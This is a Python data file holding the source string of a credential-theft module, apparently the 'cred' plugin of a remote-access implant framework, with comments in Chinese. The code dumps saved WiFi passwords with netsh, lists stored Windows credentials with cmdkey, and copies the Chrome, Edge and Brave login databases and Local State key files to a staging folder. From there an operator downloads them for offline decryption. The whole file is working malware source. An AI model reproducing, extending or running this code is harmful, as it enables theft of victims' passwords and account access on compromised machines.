# -*- coding: utf-8 -*-
"""能力包 cred 的植入体侧源码字符串（数据文件，由 plugins.py 引用）。"""

# ---------------------------------------------------------------- 凭据收集 --
_PACK_CRED = r'''
import os, subprocess, base64, shutil, tempfile, json
# sqlite3 不在模块顶层 import：exe 形态下它被 --exclude-module 剔除以省 1.3MB，
# 顶层 import 会让整个 cred 包在 exec() 阶段直接 ImportError 炸掉。
# 改为 _browser 内部按需 import，拿不到就退化成「只导出文件」。

def _wifi(ex, args, emit):
    """导出已保存的 WiFi 密码（需管理员）。"""
    lines = []
    try:
        prof = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"], stderr=subprocess.STDOUT)
        text = prof.decode("gbk", "replace")
        names = []
        for line in text.splitlines():
            if ":" in line and ("All User Profile" in line or "所有用户配置文件" in line):
                names.append(line.split(":", 1)[1].strip())
        for name in names:
            try:
                out = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", name, "key=clear"],
                    stderr=subprocess.STDOUT).decode("gbk", "replace")
                key = ""
                for l in out.splitlines():
                    if "Key Content" in l or "关键内容" in l:
                        key = l.split(":", 1)[1].strip()
                        break
                lines.append("%-30s  %s" % (name, key or "<无密码>"))
            except Exception as e:
                lines.append("%-30s  <读取失败 %s>" % (name, e))
    except Exception as e:
        emit(("wifi 导出失败: %s\n" % e).encode(), status=3)
        return
    emit(("\n".join(lines) + "\n").encode())


def _cmdkey(ex, args, emit):
    try:
        out = subprocess.check_output(["cmdkey", "/list"], stderr=subprocess.STDOUT)
        emit(out)
    except Exception as e:
        emit(("cmdkey 失败: %s\n" % e).encode(), status=3)


def _browser(ex, args, emit):
    """导出 Chrome / Edge / Brave 的 Login Data。

    mode=read（默认）用 sqlite3 直接列出 URL/账号/密码长度；
    mode=dump 只把数据库文件复制到 %TEMP%\\yj_creds 并回传路径，
    操作端再用 download 命令拉回本地离线解密。

    新版 Chromium 密码字段是 AES-GCM，密钥由 Local State + DPAPI 保护，
    这里不做解密，只负责把原料取出来。
    """
    mode = (args.get("mode") or "read").lower()
    local = os.environ.get("LOCALAPPDATA", "")
    cands = [
        ("Chrome", os.path.join(local, r"Google\Chrome\User Data\Default\Login Data")),
        ("Edge", os.path.join(local, r"Microsoft\Edge\User Data\Default\Login Data")),
        ("Brave", os.path.join(local, r"BraveSoftware\Brave-Browser\User Data\Default\Login Data")),
        ("Chrome_LocalState", os.path.join(local, r"Google\Chrome\User Data\Local State")),
        ("Edge_LocalState", os.path.join(local, r"Microsoft\Edge\User Data\Local State")),
    ]
    stage = os.path.join(tempfile.gettempdir(), "yj_creds")
    try:
        os.makedirs(stage, exist_ok=True)
    except Exception:
        pass

    sqlite3 = None
    if mode != "dump":
        try:
            import sqlite3 as _sq
            sqlite3 = _sq
        except Exception:
            sqlite3 = None

    found = []
    for name, path in cands:
        if not os.path.exists(path):
            continue
        dst = os.path.join(stage, name.replace(" ", "_"))
        try:
            shutil.copy2(path, dst)
        except Exception as e:
            found.append("%s: 复制失败 %s" % (name, e))
            continue
        if sqlite3 is None or not name.endswith(("Chrome", "Edge", "Brave")):
            found.append("%s -> %s" % (name, dst))
            continue
        try:
            conn = sqlite3.connect(dst)
            rows = conn.execute(
                "SELECT origin_url, username_value, length(password_value) "
                "FROM logins").fetchall()
            conn.close()
            found.append("%s: %d 条" % (name, len(rows)))
            for url, user, plen in rows[:200]:
                found.append("  %s | %s | pwlen=%d" % (url, user, plen))
        except Exception as e:
            found.append("%s: 解析失败 %s（已落地 %s）" % (name, e, dst))

    if not found:
        found = ["未找到浏览器凭据库"]
    if sqlite3 is None:
        found.append("")
        found.append("[!] 本 exe 为 lite 版（未内置 sqlite3），已改为只落地文件。")
        found.append("    用 download %s 拉回本地解密；" % stage)
        found.append("    重新生成时去掉 --lite（默认即完整版，内置 sqlite3 可直接解析）。")
    emit(("\n".join(found) + "\n").encode())


COMMANDS = {"wifi": _wifi, "cmdkey": _cmdkey, "browser": _browser}
'''
